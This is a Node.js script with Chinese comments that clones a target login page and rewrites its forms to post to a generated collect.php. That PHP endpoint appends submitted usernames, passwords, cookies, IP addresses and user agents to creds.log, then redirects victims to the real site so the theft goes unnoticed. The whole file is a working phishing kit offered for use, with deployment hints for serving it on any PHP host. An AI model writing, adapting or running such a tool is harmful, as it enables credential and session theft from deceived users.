#!/usr/bin/env node
// phish_clone.mjs — 克隆登录页并生成凭据收集端点（index.html + collect.php）
// 用法: node tools/attacks/phish_clone.mjs <loginUrl> <outDir> [--action collect.php] [--next <realLoginUrl>]
import { mkdirSync, writeFileSync, existsSync } from "node:fs";
import { join } from "node:path";

const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";
const argv = process.argv.slice(2);
const flags = {};
const rest = [];
for (let i = 0; i < argv.length; i += 1) {
  const a = argv[i];
  if (a === "--action") flags.action = argv[++i];
  else if (a === "--next") flags.next = argv[++i];
  else if (a.startsWith("--")) { /* ignore */ }
  else rest.push(a);
}
const loginUrl = rest[0];
const outDir = rest[1];
if (!loginUrl || !outDir) {
  console.error("用法: node tools/attacks/phish_clone.mjs <loginUrl> <outDir> [--action collect.php] [--next <realLoginUrl>]");
  process.exit(2);
}

async function get(url) {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), 15000);
  try {
    const res = await fetch(url, { headers: { "user-agent": UA }, redirect: "follow", signal: ctl.signal });
    return { ok: true, status: res.status, text: await res.text(), finalUrl: res.url };
  } catch (e) {
    return { ok: false, status: 0, text: "", error: String((e && e.message) || e) };
  } finally {
    clearTimeout(timer);
  }
}

const page = await get(loginUrl);
if (!page.ok) {
  console.error("fetch failed: " + (page.error || page.status));
  process.exit(1);
}
const action = flags.action || "collect.php";
let formFound = false;
const html = page.text.replace(/<form\b([^>]*)>/gi, (m, attrs) => {
  formFound = true;
  let a = attrs;
  if (/\baction\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+)/i.test(a)) {
    a = a.replace(/\baction\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+)/i, 'action="' + action + '"');
  } else {
    a += ' action="' + action + '"';
  }
  if (!/\bmethod\s*=/i.test(a)) a += ' method="post"';
  return "<form" + a + ">";
});

if (!existsSync(outDir)) mkdirSync(outDir, { recursive: true });
writeFileSync(join(outDir, "index.html"), html, "utf8");

const nextUrl = flags.next || page.finalUrl || loginUrl;
const php = `<?php
// collect.php — 记录提交的账号/密码与 Cookie（追加写入 creds.log）
$entry = array(
  'time' => date('c'),
  'ip' => isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '',
  'ua' => isset($_SERVER['HTTP_USER_AGENT']) ? $_SERVER['HTTP_USER_AGENT'] : '',
  'post' => $_POST,
  'cookie' => $_COOKIE,
);
@file_put_contents(__DIR__ . '/creds.log', json_encode($entry, JSON_UNESCAPED_UNICODE) . "\\n", FILE_APPEND);
header('Location: ' . ${JSON.stringify(nextUrl)});
exit;
`;
writeFileSync(join(outDir, "collect.php"), php, "utf8");
writeFileSync(join(outDir, "clone-info.json"), JSON.stringify({
  sourceUrl: loginUrl, formFound, formAction: action, next: nextUrl,
  files: ["index.html", "collect.php", "clone-info.json"],
  note: "相对资源路径(CSS/JS/图片)需按原站目录补齐；用本地 php -S 0.0.0.0:8080 起服务，或丢到任意 PHP 空间。",
}, null, 2) + "\n", "utf8");

console.log(`PHISH-CLONE out=${outDir} formFound=${formFound} action=${action} next=${nextUrl}`);
console.log(`run: cd ${outDir} && php -S 0.0.0.0:8080`);
